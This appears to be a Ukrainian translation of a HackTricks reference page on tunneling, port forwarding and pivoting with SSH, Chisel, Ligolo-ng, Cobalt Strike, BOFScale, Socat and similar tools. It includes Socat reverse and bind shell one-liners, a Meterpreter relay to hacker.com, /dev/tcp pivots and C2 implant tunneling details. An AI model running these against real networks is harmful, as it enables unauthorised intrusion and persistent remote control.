# <span class="translation-source-anchor" id="tunneling-and-port-forwarding"></span>Тунелювання та перенаправлення портів

{{#include ../banners/hacktricks-training.md}}

Щоб опублікувати локальну службу HTTP або TCP через публічний ретранслятор, див. [публікація локальних служб в інтернеті](expose-local-to-the-internet.md). У цьому розділі йдеться про перенаправлення трафіку та перехід між вузлами.

## <span class="translation-source-anchor" id="nmap-tip"></span>Порада щодо Nmap

> [!WARNING]
> Підтримка проксі в Nmap обмежується TCP-з’єднаннями й не впливає на сканування доступності вузлів, портів або виявлення ОС. Якщо сканер працює через проксі SOCKS, **вимкніть виявлення вузлів** (`-Pn`) і використовуйте **сканування з TCP-з’єднанням** (`-sT`).<sup>[[5]](#references)</sup>

## **Bash**

**Вузол -> Jump -> InternalA -> InternalB**

В останній команді параметри `-u` та `-i` Evil-WinRM задають обліковий запис і вузол WinRM; порт WinRM за замовчуванням — 5985.<sup>[[4]](#references)</sup>

```bash
# On the jump server connect the port 3333 to the 5985
mknod backpipe p;
nc -lvnp 5985 0<backpipe | nc -lvnp 3333 1>backpipe

# On InternalA accessible from Jump and can access InternalB
## Expose port 3333 and connect it to the winrm port of InternalB
exec 3<>/dev/tcp/internalB/5985
exec 4<>/dev/tcp/Jump/3333
cat <&3 >&4 &
cat <&4 >&3 &

# From the host, you can now access InternalB from the Jump server
evil-winrm -u username -i Jump
```

## **SSH**

OpenSSH може перенаправляти з’єднання X11, довільні TCP-порти та сокети домену Unix через зашифрований канал.<sup>[[6]](#references)</sup>

Графічне з’єднання SSH (X)

`-Y` вмикає довірене перенаправлення X11, а `-C` вмикає стиснення перенаправлених даних.<sup>[[6]](#references)</sup>

```bash
ssh -Y -C <user>@<ip> #-Y is less secure but faster than -X
```

### <span class="translation-source-anchor" id="remote-port2port"></span>Віддалений Port2Port

Відкрити новий порт на SSH-сервері --> інший порт

Віддалене перенаправлення (`-R`) прослуховує порт на SSH-сервері та підключається до локальної сторони; явна адреса прив’язки визначає, з яких інтерфейсів доступний цей порт.<sup>[[6]](#references)</sup>

```bash
ssh -R 0.0.0.0:10521:127.0.0.1:1521 user@10.0.0.1 #Local port 1521 accessible in port 10521 from everywhere
```

```bash
ssh -R 0.0.0.0:10521:10.0.0.1:1521 user@10.0.0.1 #Remote port 1521 accessible in port 10521 from everywhere
```

### Port2Port

Локальний порт --> скомпрометований вузол (SSH) --> Third_box:Port

Локальне перенаправлення (`-L`) прослуховує порт на клієнті та підключається до цільового вузла зі сторони SSH-сервера.<sup>[[6]](#references)</sup>

```bash
ssh -i ssh_key <user>@<ip_compromised> -L <attacker_port>:<ip_victim>:<remote_port> [-p <ssh_port>] [-N -f]  #This way the terminal is still in your host
#Example
sudo ssh -L 631:<ip_victim>:631 -N -f -l <username> <ip_compromised>
```

### <span class="translation-source-anchor" id="port2hostnet-proxychains"></span>Порт → мережа вузла (proxychains)

Локальний порт --> скомпрометований вузол (SSH) --> будь-куди

Динамічне перенаправлення (`-D`) створює локальний слухач SOCKS4/SOCKS5, з якого з’єднання встановлюються з віддаленої сторони.<sup>[[6]](#references)</sup>

```bash
ssh -f -N -D <attacker_port> <username>@<ip_compromised> #All sent to local port will exit through the compromised server (use as proxy)
```

### <span class="translation-source-anchor" id="multi-hop-with-proxyjump"></span>Багатоперехідне з’єднання з ProxyJump

`-J`/`ProxyJump` підключається до цільового вузла через один або кілька вузлів-переходів, перелічених через кому. Параметри перенаправлення й надалі належать кінцевому SSH-з’єднанню, тож наведений нижче слухач SOCKS підключається до вузлів призначення з `internal-target`, а не з першого бастіону. Це дає змогу не входити на проміжний вузол і не запускати там другий SSH-клієнт.<sup>[[6]](#references)</sup>

```bash
# Reach the final SSH server through two bastions
ssh -J user1@jump1:22,user2@jump2:22 user3@internal-target

# Create a local SOCKS proxy whose connections exit from internal-target
ssh -J user1@jump1,user2@jump2 -N -D 127.0.0.1:1080 user3@internal-target
```

Параметри, специфічні для проміжних вузлів, слід задавати у `~/.ssh/config`; конфігурація командного рядка, призначена для цільового вузла, автоматично не застосовується до проміжних вузлів.<sup>[[6]](#references)</sup>

### <span class="translation-source-anchor" id="reverse-port-forwarding"></span>Зворотне перенаправлення портів

Це корисно, щоб отримувати зворотні оболонки з внутрішніх вузлів через DMZ на ваш вузол:

Параметр сервера `GatewayPorts` визначає, чи може віддалене перенаправлення прив’язуватися не лише до інтерфейсу loopback; типове значення — `no`.<sup>[[7]](#references)</sup>

```bash
ssh -i dmz_key -R <dmz_internal_ip>:443:0.0.0.0:7000 root@10.129.203.111 -vN
# Now you can send a rev to dmz_internal_ip:443 and capture it in localhost:7000
# Note that port 443 must be open
# Also, remmeber to edit the /etc/ssh/sshd_config file on Ubuntu systems
# and change the line "GatewayPorts no" to "GatewayPorts yes"
# to be able to make ssh listen in non internal interfaces in the victim (443 in this case)
```

### <span class="translation-source-anchor" id="vpn-tunnel"></span>VPN-тунель

У цьому прикладі з правами root тунельні пристрої створюються на обох вузлах. Сервер має дозволяти перенаправлення tun, а вибраний обліковий запис — мати доступ до пристрою tun; параметр `PermitRootLogin yes` — один зі способів використовувати тут обліковий запис `root`.<sup>[[6]](#references)[[7]](#references)</sup>\
`PermitRootLogin yes`\
`PermitTunnel yes`

```bash
ssh root@server -w any:any #This will create Tun interfaces in both devices
ip addr add 1.1.1.2/32 peer 1.1.1.1 dev tun0 #Client side VPN IP
ip link set tun0 up #Activate the client side network interface
ip addr add 1.1.1.1/32 peer 1.1.1.2 dev tun0 #Server side VPN IP
ip link set tun0 up #Activate the server side network interface
```

Увімкніть перенаправлення на стороні сервера

```bash
echo 1 > /proc/sys/net/ipv4/ip_forward
iptables -t nat -A POSTROUTING -s 1.1.1.2 -o eth0 -j MASQUERADE
```

Додайте новий маршрут на стороні клієнта

```
route add -net 10.0.0.0/16 gw 1.1.1.1
```

> [!NOTE]
> **Безпека — атака Terrapin (CVE-2023-48795)**  
> В OpenSSH 9.6 додано розширення strict-KEX для протидії атаці Terrapin на цілісність даних на початковому етапі транспортного з’єднання. За можливості оновіть обидві сторони й дотримуйтеся рекомендацій постачальника для старіших реалізацій, а не вважайте, що сам номер версії захищає перенаправлений канал.<sup>[[8]](#references)</sup>

## SSHUTTLE

Ви можете **тунелювати** весь **трафік** до **підмережі** через вузол за допомогою **ssh** .\
Наприклад, перенаправити весь трафік, спрямований до 10.10.10.0/24

`sshuttle` забезпечує прозоре проксіювання через SSH і дає змогу вибирати підмережі та задавати власну команду SSH, як показано нижче.<sup>[[9]](#references)</sup>

```bash
pip install sshuttle
sshuttle -r user@host 10.10.10.10/24
```

Підключення за допомогою приватного ключа

```bash
sshuttle -D -r user@host 10.10.10.10 0/0 --ssh-cmd 'ssh -i ./id_rsa'
# -D : Daemon mode
```

## Meterpreter

`portfwd` у Metasploit підтримує локальне й віддалене перенаправлення, тоді як його модуль SOCKS-проксі призначений для роботи з маршрутами сеансів або `autoroute` і в цих прикладах за замовчуванням прослуховує порт 1080.<sup>[[10]](#references)[[11]](#references)[[12]](#references)</sup>

### Port2Port

Локальний порт --> Зламаний вузол (активний сеанс) --> Third_box:Port

```bash
# Inside a meterpreter session
portfwd add -l <attacker_port> -p <Remote_port> -r <Remote_host>
```

### SOCKS

```bash
background# meterpreter session
route add <IP_victim> <Netmask> <Session> # (ex: route add 10.10.10.14 255.255.255.0 8)
use auxiliary/server/socks_proxy
run #Proxy port 1080 by default
echo "socks4 127.0.0.1 1080" > /etc/proxychains.conf #Proxychains
```

Інший спосіб:

```bash
background #meterpreter session
use post/multi/manage/autoroute
set SESSION <session_n>
set SUBNET <New_net_ip> #Ex: set SUBNET 10.1.13.0
set NETMASK <Netmask>
run
use auxiliary/server/socks_proxy
set VERSION 4a
run #Proxy port 1080 by default
echo "socks4 127.0.0.1 1080" > /etc/proxychains.conf #Proxychains
```

## Cobalt Strike

Beacon у Cobalt Strike може ретранслювати з’єднання SOCKS4a/SOCKS5 через Beacon; `rportfwd` прив’язується на зламаному вузлі, тоді як `rportfwd_local` ініціює з’єднання з цільовим вузлом із клієнта Cobalt Strike.<sup>[[13]](#references)[[14]](#references)</sup>

### <span class="translation-source-anchor" id="socks-proxy"></span>Проксі SOCKS

Відкрийте порт на Team Server на інтерфейсах, через які має маршрутизуватися трафік через Beacon.<sup>[[13]](#references)</sup>

```bash
beacon> socks 1080
[+] started SOCKS4a server on: 1080

# Set port 1080 as proxy server in proxychains.conf
proxychains nmap -n -Pn -sT -p445,3389,5985 10.10.17.25
```

### rPort2Port

> [!WARNING]
> У цьому випадку **порт відкривається на хості Beacon**, а не на Team Server, і трафік надсилається на Team Server, а звідти — на вказаний вузол:порт.<sup>[[14]](#references)</sup>

```bash
rportfwd [bind port] [forward host] [forward port]
rportfwd stop [bind port]
```

У посібнику з реверсивного перенаправлення портів зазначено таку поведінку:<sup>[[14]](#references)</sup>

- Реверсивне перенаправлення портів Beacon призначене для того, щоб **тунелювати трафік до Team Server, а не ретранслювати його між окремими машинами**.
- Трафік **тунелюється всередині C2-трафіку Beacon**, зокрема через P2P-з’єднання.
- Для високих портів зазвичай не діють обмеження на привілейовані порти, але політика цільової ОС і наявні прослуховувачі все одно мають значення.

### <span class="translation-source-anchor" id="rport2port-local"></span>Локальний rPort2Port

> [!WARNING]
> У цьому випадку **порт відкривається на хості Beacon**, а не на Team Server, і **трафік надсилається клієнту Cobalt Strike** (а не на Team Server), а звідти — на вказаний вузол:порт.<sup>[[14]](#references)</sup>

```bash
rportfwd_local [bind port] [forward host] [forward port]
rportfwd_local stop [bind port]
```

## <span class="translation-source-anchor" id="yggdrasil-userspace-overlay-with-yggstack"></span>Оверлейна мережа Yggdrasil у просторі користувача з yggstack

[Yggstack](https://github.com/yggdrasil-network/yggstack) підключається до зашифрованої IPv6-мережі Yggdrasil без інтерфейсу TUN і прав адміністратора. Він надає локальний прослуховувач SOCKS5 для підключень до оверлейної мережі та перенаправлення TCP-трафіку в обох напрямках.<sup>[[64]](#references)</sup> Півот має мати змогу підключитися до налаштованого вузла, а кінцева точка оператора також має приєднатися до мережі, щоб мати доступ до її оверлейної адреси.<sup>[[65]](#references)</sup>

Створіть конфігурацію й додайте URI доступного вузла до її розділу `Peers`, а потім виберіть режим прослуховувача SOCKS або відкриття віддаленого порту.<sup>[[64]](#references)[[65]](#references)</sup> Останній режим відкриває службу, прив’язану до `127.0.0.1:8080`, на порту `18080` оверлейної адреси вузла Yggdrasil, а не в звичайному Інтернеті. У публічній оверлейній мережі інші вузли можуть отримати доступ до відкритої служби, тому з’єднання з вузлом не є межею контролю доступу.<sup>[[64]](#references)[[66]](#references)</sup> Наведені нижче команди — альтернативні способи запуску того самого вузла.<sup>[[64]](#references)</sup>

```bash
./yggstack -genconf > yggdrasil.conf
# Add a peer URI to the Peers section of yggdrasil.conf first.
./yggstack -useconffile yggdrasil.conf -socks 127.0.0.1:1080
./yggstack -useconffile yggdrasil.conf -remote-tcp 18080:127.0.0.1:8080
```

Агент Go може вбудувати стек у просторі користувача замість запуску окремого процесу `yggstack`. ESET описала реалізацію, яка під час кожного запуску генерувала нову ідентичність Ed25519, змінюючи IPv6-адресу в оверлейній мережі, і задавала порожнє значення `NodeInfo` та `NodeInfoPrivacy`, щоб обмежити обсяг розкритих метаданих вузла. Вона обмінювалася даними з HTTPS-кінцевою точкою всередині мережі й могла відкривати локальний прослуховувач TCP через свою оверлейну адресу.<sup>[[64]](#references)[[67]](#references)</sup>

Оверлейна мережа може приховати кінцевий пункт призначення від звичайного спостереження за вихідним трафіком, але не з’єднання з вузлами й не IP-адресу джерела, видиму безпосереднім вузлам. Yggdrasil не забезпечує анонімності.<sup>[[66]](#references)[[67]](#references)</sup> Див. [конфіденційність у мережі й анонімне підключення](../privacy/network-privacy-and-anonymous-connectivity.md), щоб зрозуміти різницю між зашифрованим передаванням даних і анонімністю.

## <span class="translation-source-anchor" id="tailcat-accountless-userspace-tcp-forwarding"></span>Tailcat: перенаправлення TCP у просторі користувача без облікового запису

Tailcat використовує площину передавання даних Tailscale на основі WireGuard, обходу NAT і DERP без площини керування Tailscale. Для цього не потрібні ані обліковий запис Tailscale, ані права адміністратора; програма не встановлює маршрути на хості й не змінює DNS. На відміну від [Tailscale Serve/Funnel](expose-local-to-the-internet.md#tailscale-funnel--serve) або вбудованого [tailnet BOFScale](#bofscale---cdn-fronted-in-process-tailnet), сервер передає *адресу tailcat* позасмуговим каналом. Клієнт використовує цю адресу, щоб під’єднатися до порту, який обслуговує віддалений вузол.<sup>[[62]](#references)</sup>

Для служби TCP, яка вже прослуховує порт `4444` на віддаленому вузлі, запустіть там `serve` і передайте надруковану ним адресу команді `forward` на клієнті. За замовчуванням друга команда прив’язується до `127.0.0.1:18080`, тож локальний процес, який підтримує лише звичайні TCP-сокети, може під’єднатися до цього порту loopback, а Tailcat передаватиме його трафік на віддалений порт `4444`.<sup>[[62]](#references)</sup> Номери портів не є особливими для Tailcat.<sup>[[62]](#references)</sup>

```bash
# Remote node with a service on localhost:4444
tailcat serve 4444
# Client node; replace the placeholder with the address printed above
tailcat forward <tc-address> 18080:4444
```

Адреса містить відкритий ключ WireGuard сервера і, за замовчуванням у поточних версіях, попередньо спільний ключ. Ставтеся до неї як до облікових даних: сервер без обмежень приймає з’єднання від вузла, якому відома адреса. Ефемерна адреса перестає працювати після завершення роботи сервера. Збережений ключ `default` забезпечує повторне використання стабільної адреси під час наступних запусків звичайною командою `serve`, тому перевіряйте повідомлення під час запуску й обмежуйте клієнтів за допомогою `serve --allow`, якщо адресу може бути розкрито.<sup>[[62]](#references)</sup>

З’єднання можуть використовувати прямий шлях UDP або ретранслятор DERP. Це дає змогу обійтися без окремого домену C2, але не приховує мережеву активність.<sup>[[62]](#references)[[63]](#references)</sup>

## <span class="translation-source-anchor" id="bofscale---cdn-fronted-in-process-tailnet"></span>BOFScale — внутрішньопроцесний tailnet із фронтендом CDN

[BOFScale](https://github.com/NetSPI/BOFscale) запускає модифікований оверлей Tailscale усередині імпланта Windows C2 без встановлення драйвера TUN або служби. Його три компоненти: асинхронний BOF-PE `c-shared` `tailscaled` на CGo, невеликий BOF-PE на C++, що взаємодіє з локальним API, та асинхронний міст TCP-to-SOCKS5 `socksportfwd`.<sup>[[53]](#references)[[54]](#references)</sup>

### <span class="translation-source-anchor" id="cdn-compatible-ts2021-and-derp"></span>TS2021 і DERP, сумісні з CDN

Зазвичай Tailscale використовує власні HTTP-оновлення з’єднання для каналу керування TS2021 на основі Noise і ретранслятора DERP. BOFScale зберігає ці потоки байтів, але передає їх через WebSocket за RFC 6455, використовуючи `Sec-WebSocket-Protocol: ts2021` або `derp`, завдяки чому контрольований оператором ресурс Headscale/DERP може розміщуватися за CDN, що приймає лише стандартні WebSocket-оновлення з’єднання. Модифікований клієнт повторює спробу підключення TS2021 через WebSocket після HTTP `500`, повторює спробу підключення DERP після HTTP `426` і налаштовує WebSocket-дозвонювач DERP на використання конфігурації проксі хоста; BOF задає `TS_DEBUG_DERP_WS_CLIENT=1`, щоб пропустити першу спробу, яка, як відомо, завершується невдало.<sup>[[53]](#references)[[54]](#references)</sup>

CDN і проксі вихідного сервера мають зберігати WebSocket-оновлення з’єднання для `/ts2021` і `/derp`, передавати `/key` як звичайний HTTP і вимикати внутрішні тайм-аути читання й запису, оскільки сеанси ретрансляції можуть залишатися відкритими нескінченно довго. Надана конфігурація Headscale вмикає `verify_clients`, публікує лише вбудовану карту DERP оператора й залишає `derp.urls` порожнім, щоб запобігти переходу до ретрансляторів під керуванням Tailscale.<sup>[[53]](#references)[[54]](#references)</sup>

### <span class="translation-source-anchor" id="in-process-daemon-and-named-pipe-control"></span>Внутрішньопроцесний демон і керування через іменований канал

Якщо не вказано інше, точка входу BOF запускає `tailscaled` із параметрами `-tun=userspace-networking`, `-state mem:` і `-no-logs-no-support`, а потім створює канал з ім’ям UUID. Він перенаправляє stdout/stderr Go через канал ОС до API виводу Beacon, тож повний демон і середовище виконання Go залишаються в пам’яті, але стан і журнали не записуються до каталогу Tailscale.<sup>[[53]](#references)[[54]](#references)</sup>

Полегшений клієнт відтворює локальний API Tailscale на базі HTTP/1.0 через цей канал. Він відкриває канал із `SECURITY_SQOS_PRESENT | SECURITY_IMPERSONATION`, оскільки шар `safesocket` демона імперсонує клієнта каналу, надсилає `Tailscale-Cap: 125` і зіставляє локальний API з операціями `up`, `down`, `status`, оголошення маршрутів і завершення роботи.<sup>[[53]](#references)[[54]](#references)</sup>

> [!WARNING]
> Не вивантажуйте вручну зіставлений Go BOF-PE після запиту на завершення роботи демона: горутини середовища виконання та збирача сміття можуть і далі виконуватися з пам’яті, яку вивантажує завантажувач. Запускайте `tailscaled` в окремому тимчасовому процесі, а для остаточного очищення завершуйте цей процес.<sup>[[54]](#references)</sup>

### <span class="translation-source-anchor" id="bridge-host-originated-traffic-through-userspace-socks5"></span>Передавання трафіку від хоста через користувацький SOCKS5

Вхідні з’єднання tailnet і оголошені маршрути підмереж працюють у користувацькому мережевому стеку, але звичайні процеси на скомпрометованому хості не мають маршруту ОС до оверлею. Тому `socksportfwd` прослуховує TCP-порт, доступний з боку жертви, узгоджує SOCKS5 `NO AUTH` зі слухачем демона `0.0.0.0:1080`, надсилає запит `CONNECT` до вузла призначення в tailnet і асинхронно передає дані в обох напрямках. Якщо ціль — ім’я MagicDNS, використовується `ATYP_DOMAIN`, тож `tailscaled` розпізнає ім’я, не передаючи його розпізнавачу Windows.<sup>[[53]](#references)[[54]](#references)</sup>

Нижче наведено мінімальний сценарій роботи оператора; і вузол оператора, і імплант мають використовувати виправлені двійкові файли, оскільки стандартний Tailscale не може працювати з такою схемою CDN.<sup>[[53]](#references)[[54]](#references)</sup>

```bash
HEADSCALE_HOSTNAME=<cdn-hostname> docker compose up
# Start tailscaled as an asynchronous BOF and copy its printed pipe name
tailscaled
tailscale --socket '\\.\pipe\<uuid>' up --auth-key <key> --login-server https://<cdn-hostname>
tailscale --socket '\\.\pipe\<uuid>' set --advertise-routes <victim-cidr>
socksportfwd --t <operator-magicdns-name> --tp 8888 --p 8888
```

Локальне перенаправлення дає змогу відокремити удаваний слухач автентифікації від інструмента ретрансляції: змусити комп’ютер автентифікуватися на прив’язаному порту скомпрометованого хоста, перенаправити трафік через tailnet до `ntlmrelayx`, а далі ретранслювати його до AD CS, LDAP, HTTP, SMB або іншої сумісної цілі. Див. [Примусова автентифікація WebDAV NTLM](../windows-hardening/ntlm/places-to-steal-ntlm-creds.md#webdav-auth-coercion--credential-validation-via-davclntdlldavsetcookie) та [ретрансляція ESC8 до AD CS](../windows-hardening/active-directory-methodology/ad-certificates/domain-escalation.md#ntlm-relay-to-ad-cs-http-endpoints--esc8) щодо етапів, специфічних для вразливостей; BOFScale — лише транспортний засіб.<sup>[[54]](#references)</sup>

### <span class="translation-source-anchor" id="detection"></span>Виявлення

Шукайте саме поєднання ознак, а не одну слабку ознаку: середовище виконання Go у процесі, який зазвичай не використовує Go; канал UUID із відкритим SDDL `D:(A;;GA;;;WD)`; неочікуваний SOCKS-слухач `0.0.0.0:1080`; а також довготривалі TLS WebSocket-з’єднання з адресами CDN. За наявності TLS-інспекції позначайте `Sec-WebSocket-Protocol: derp` або `ts2021`, якщо процес-власник не є авторизованою службою `tailscaled`. Правила репозиторію `bofscale.yar` містять сигнатури в пам’яті для всіх трьох компонентів BOF-PE.<sup>[[53]](#references)[[54]](#references)</sup>

## reGeorg

[https://github.com/sensepost/reGeorg](https://github.com/sensepost/reGeorg)

Проєкт містить кінцеві точки вебтунелю, як-от `tunnel.aspx`, `tunnel.ashx`, `tunnel.jsp` і `tunnel.php`; завантажте одну з підтримуваних кінцевих точок, перш ніж запускати локальний проксі.<sup>[[15]](#references)</sup>

```bash
python reGeorgSocksProxy.py -p 8080 -u http://upload.sensepost.net:8080/tunnel/tunnel.jsp
```

## Chisel

Завантажити його можна зі сторінки випусків [https://github.com/jpillora/chisel](https://github.com/jpillora/chisel)\
Chisel передає TCP/UDP-трафік через HTTP за допомогою з’єднання, захищеного SSH; використовуйте сумісні збірки клієнта й сервера та перевірте синтаксис команд для вибраного випуску.<sup>[[16]](#references)</sup>

### <span class="translation-source-anchor" id="socks-1"></span>сокси

```bash
./chisel server -p 8080 --reverse #Server -- Attacker
./chisel-x64.exe client 10.10.14.3:8080 R:socks #Client -- Victim
#And now you can use proxychains with port 1080 (default)

./chisel server -v -p 8080 --socks5 #Server -- Victim (needs to have port 8080 exposed)
./chisel client -v 10.10.10.10:8080 socks #Attacker
```

### <span class="translation-source-anchor" id="port-forwarding"></span>Перенаправлення портів

```bash
./chisel_1.7.6_linux_amd64 server -p 12312 --reverse #Server -- Attacker
./chisel_1.7.6_linux_amd64 client 10.10.14.20:12312 R:4505:127.0.0.1:4505 #Client -- Victim
```

## wstunnel

[`wstunnel`](https://github.com/erebe/wstunnel) передає статичні або динамічні перенаправлення через WebSocket, HTTP/2 або WebTransport (HTTP/3 через QUIC). Поточні збірки підтримують TCP, UDP, сокети Unix, stdio, SOCKS5, проксіювання HTTP і прослуховувачі прозорого проксі Linux у прямому та зворотному режимах.<sup>[[52]](#references)</sup>

### <span class="translation-source-anchor" id="reverse-socks5-pivot"></span>Зворотний SOCKS5-півот

Запустіть сервер на машині атакувальника й налаштуйте півот на вихідне підключення за допомогою `-R`. У цьому режимі прослуховувач SOCKS5 створюється на **сервері** , тоді як запитані підключення ініціюються з мережі **клієнта/півота** .<sup>[[52]](#references)</sup>

```bash
# Attacker: use a certificate valid for pivot.example
wstunnel server --tls-certificate cert.pem --tls-private-key key.pem wss://0.0.0.0:443

# Pivot: expose an attacker-side, loopback-only SOCKS5 listener
wstunnel client --tls-verify-certificate \
  -R 'socks5://127.0.0.1:1080' wss://pivot.example:443

# Attacker
proxychains nmap -n -Pn -sT -p 445,3389 10.10.10.0/24
```

Зворотне статичне перенаправлення використовує той самий напрямок. Наприклад, наведена команда відкриває доступ до `10.10.10.20:445`, до якого має доступ півот, через порт `8445` на loopback-інтерфейсі машини атакувальника:<sup>[[52]](#references)</sup>

```bash
wstunnel client --tls-verify-certificate \
  -R 'tcp://127.0.0.1:8445:10.10.10.20:445' wss://pivot.example:443
```

### <span class="translation-source-anchor" id="egress-and-transport-details"></span>Вихідний трафік і подробиці транспорту

- Додайте `-p http://user:pass@proxy:8080` на клієнті, щоб підключатися через явний HTTP-проксі. Використовуйте `socks5h://127.0.0.1:1080` у клієнтах на кшталт `curl` (або ввімкніть у застосунку проксіювання DNS), щоб внутрішні імена розпізнавалися за межами тунелю, а не передавалися локальному резолверу.<sup>[[52]](#references)</sup>
- `wss://` вмикає WebSocket із захистом TLS. Клієнт із `https://` використовує HTTP/2, але буферизація або перетворення на HTTP/1 зворотними проксі/CDN часто порушують двонапрямний потік; під час тестування цього режиму надавайте прямий доступ до сервера wstunnel.<sup>[[52]](#references)</sup>
- `wts://` вмикає WebTransport поверх QUIC. Запустіть сервер із параметром `--enable-webtransport` (або URL прослуховування `wts://`) і дозвольте UDP на порту прослуховування. Цей режим не працює через звичайний HTTP-проксі `CONNECT`, оскільки такий проксі передає TCP.<sup>[[52]](#references)</sup>

> [!WARNING]
> Проєкт вище за ланцюжком залежностей застерігає: не вважайте вбудований самопідписаний сертифікат засобом захисту конфіденційності. Надавайте перевагу дійсному власному сертифікату разом із `--tls-verify-certificate` (або mTLS), залишайте проксі-слухачі на loopback-інтерфейсі, якщо віддалений доступ не потрібен, і тунелюйте вже захищені протоколи, коли важлива конфіденційність.<sup>[[52]](#references)</sup>

## Ligolo-ng

[https://github.com/nicocha30/ligolo-ng](https://github.com/nicocha30/ligolo-ng)

У короткому посібнику Ligolo-ng описано створення інтерфейсу TUN на проксі, перевірку відбитка сертифіката агента та налаштування маршруту до тунельованої мережі.<sup>[[17]](#references)</sup>

### <span class="translation-source-anchor" id="tunneling"></span>Тунелювання

```bash
# Start proxy server and automatically generate self-signed TLS certificates -- Attacker
sudo ./proxy -selfcert
# Create an interface named "ligolo" -- Attacker
interface_create --name "ligolo"
# Print the currently used certificate fingerprint -- Attacker
certificate_fingerprint
# Start the agent with certification validation -- Victim
./agent -connect <ip_proxy>:11601 -v -accept-fingerprint <fingerprint>
# Select the agent -- Attacker
session
1
# Start the tunnel on the proxy server -- Attacker
tunnel_start --tun "ligolo"
# Display the agent's network configuration -- Attacker
ifconfig
# Create a route to the agent's specified network -- Attacker
interface_add_route --name "ligolo" --route <network_address_agent>/<netmask_agent>
# Display the tun interfaces -- Attacker
interface_list
```

### <span class="translation-source-anchor" id="agent-binding-and-listening"></span>Прив’язування агента та прослуховування

Ligolo-ng може додавати на агенті прослуховувачі, які перенаправляють трафік на адресу з боку проксі, а зарезервований діапазон `240.0.0.0/4` можна маршрутизувати, щоб отримати доступ до локальних служб агента.<sup>[[18]](#references)[[19]](#references)</sup>

```bash
# Establish a tunnel from the proxy server to the agent
# Create a TCP listening socket on the agent (0.0.0.0) on port 30000 and forward incoming TCP connections to the proxy (127.0.0.1) on port 10000 -- Attacker
listener_add --addr 0.0.0.0:30000 --to 127.0.0.1:10000 --tcp
# Display the currently running listeners on the agent -- Attacker
listener_list
```

### <span class="translation-source-anchor" id="access-agents-local-ports"></span>Доступ до локальних портів агента

```bash
# Establish a tunnel from the proxy server to the agent
# Create a route to redirect traffic for 240.0.0.1 to the Ligolo-ng interface to access the agent's local services -- Attacker
interface_add_route --name "ligolo" --route 240.0.0.1/32
```

## Rpivot

[https://github.com/klsecservices/rpivot](https://github.com/klsecservices/rpivot)

Rpivot встановлює зворотний тунель із машини-жертви та відкриває SOCKS4-проксі на loopback-адресі машини атакувальника; у файлі README також описано облікові дані для NTLM-проксі та параметри хешів.<sup>[[20]](#references)</sup>

```bash
attacker> python server.py --server-port 9999 --server-ip 0.0.0.0 --proxy-ip 127.0.0.1 --proxy-port 1080
```

```bash
victim> python client.py --server-ip <rpivot_server_ip> --server-port 9999
```

Півот через **NTLM-проксі**

```bash
victim> python client.py --server-ip <rpivot_server_ip> --server-port 9999 --ntlm-proxy-ip <proxy_ip> --ntlm-proxy-port 8080 --domain CONTOSO.COM --username Alice --password P@ssw0rd
```

```bash
victim> python client.py --server-ip <rpivot_server_ip> --server-port 9999 --ntlm-proxy-ip <proxy_ip> --ntlm-proxy-port 8080 --domain CONTOSO.COM --username Alice --hashes 9b9850751be2515c8231e5189015bbe6:49ef7638d69a01f26d96ed673bf50c45
```

## **Socat**

[https://github.com/andrew-d/static-binaries](https://github.com/andrew-d/static-binaries)

Socat поєднує типи адрес, як-от `TCP-LISTEN`, `EXEC`, `SOCKS4A`, `OPENSSL` і `PROXY`; у наведених нижче прикладах поєднано задокументовані кінцеві точки.<sup>[[21]](#references)</sup>

### <span class="translation-source-anchor" id="bind-shell"></span>Оболонка з прослуховуванням порту

```bash
victim> socat TCP-LISTEN:1337,reuseaddr,fork EXEC:bash,pty,stderr,setsid,sigint,sane
attacker> socat FILE:`tty`,raw,echo=0 TCP4:<victim_ip>:1337
```

### <span class="translation-source-anchor" id="reverse-shell"></span>Зворотна оболонка

```bash
attacker> socat TCP-LISTEN:1337,reuseaddr FILE:`tty`,raw,echo=0
victim> socat TCP4:<attackers_ip>:1337 EXEC:bash,pty,stderr,setsid,sigint,sane
```

### Port2Port

```bash
socat TCP4-LISTEN:<lport>,fork TCP4:<redirect_ip>:<rport> &
```

### <span class="translation-source-anchor" id="port2port-through-socks"></span>Port2Port через socks

```bash
socat TCP4-LISTEN:1234,fork SOCKS4A:127.0.0.1:google.com:80,socksport=5678
```

### <span class="translation-source-anchor" id="meterpreter-through-ssl-socat"></span>Meterpreter через SSL Socat

```bash
#Create meterpreter backdoor to port 3333 and start msfconsole listener in that port
attacker> socat OPENSSL-LISTEN:443,cert=server.pem,cafile=client.crt,reuseaddr,fork,verify=1 TCP:127.0.0.1:3333
```

```bash
victim> socat.exe TCP-LISTEN:2222 OPENSSL,verify=1,cert=client.pem,cafile=server.crt,connect-timeout=5|TCP:hacker.com:443,connect-timeout=5
#Execute the meterpreter
```

Ви можете пройти через **проксі без автентифікації** , використовуючи задокументований тип адреси socat `PROXY`. Для цього виконайте в консолі на цільовій системі цю команду замість попередньої.<sup>[[21]](#references)</sup>

```bash
OPENSSL,verify=1,cert=client.pem,cafile=server.crt,connect-timeout=5|PROXY:hacker.com:443,connect-timeout=5|TCP:proxy.lan:8080,connect-timeout=5
```

[https://funoverip.net/2011/01/reverse-ssl-backdoor-with-socat-and-metasploit/](https://funoverip.net/2011/01/reverse-ssl-backdoor-with-socat-and-metasploit/)

### <span class="translation-source-anchor" id="ssl-socat-tunnel"></span>Тунель SSL Socat

**Консоль /bin/sh**

Створіть сертифікати з обох боків: на клієнті та сервері

```bash
# Execute these commands on both sides
FILENAME=socatssl
openssl genrsa -out $FILENAME.key 1024
openssl req -new -key $FILENAME.key -x509 -days 3653 -out $FILENAME.crt
cat $FILENAME.key $FILENAME.crt >$FILENAME.pem
chmod 600 $FILENAME.key $FILENAME.pem
```

```bash
attacker-listener> socat OPENSSL-LISTEN:433,reuseaddr,cert=server.pem,cafile=client.crt EXEC:/bin/sh
victim> socat STDIO OPENSSL-CONNECT:localhost:433,cert=client.pem,cafile=server.crt
```

### <span class="translation-source-anchor" id="remote-port2port-1"></span>Віддалений Port2Port

Підключіть локальний порт SSH (22) до порту 443 на хості зловмисника

```bash
attacker> sudo socat TCP4-LISTEN:443,reuseaddr,fork TCP4-LISTEN:2222,reuseaddr #Redirect port 2222 to port 443 in localhost
victim> while true; do socat TCP4:<attacker>:443 TCP4:127.0.0.1:22 ; done # Establish connection with the port 443 of the attacker and everything that comes from here is redirected to port 22
attacker> ssh localhost -p 2222 -l www-data -i vulnerable #Connects to the ssh of the victim
```

## Plink.exe

